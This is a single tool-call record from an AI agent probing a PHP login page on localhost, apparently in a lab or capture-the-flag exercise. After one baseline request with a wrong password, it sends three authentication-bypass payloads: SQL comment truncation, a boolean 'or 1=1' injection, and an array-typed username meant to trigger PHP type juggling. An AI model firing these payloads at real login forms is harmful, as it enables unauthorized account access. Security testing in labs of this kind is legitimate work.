# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"返回登录失败提示","identifier":"baseline_wrong_pass","params":{"form":{"password":"wrongpass","username":"admin"},"max-body-size":1500,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php"},"reason":"建立错误口令基线响应","tool_name":"do_http_request"},{"expectations":"若存在注入可能登录成功","identifier":"sqli_comment_admin","params":{"form":{"password":"x","username":"admin' -- -"},"max-body-size":1500,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php"},"reason":"测试用户名 SQL 注释截断","tool_name":"do_http_request"},{"expectations":"若存在注入可能登录成功","identifier":"sqli_or_true","params":{"form":{"password":"x","username":"admin' or '1'='1"},"max-body-size":1500,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php"},"reason":"测试用户名布尔注入","tool_name":"do_http_request"},{"expectations":"可能出现警告或认证绕过","identifier":"array_username","params":{"body":"username[]=admin\u0026password=x","headers":{"Content-Type":"application/x-www-form-urlencoded"},"max-body-size":1500,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php"},"reason":"测试 username 传数组触发 PHP 类型绕过","tool_name":"do_http_request"}],"identifier":"login_variants_baseline_sqli"}
```

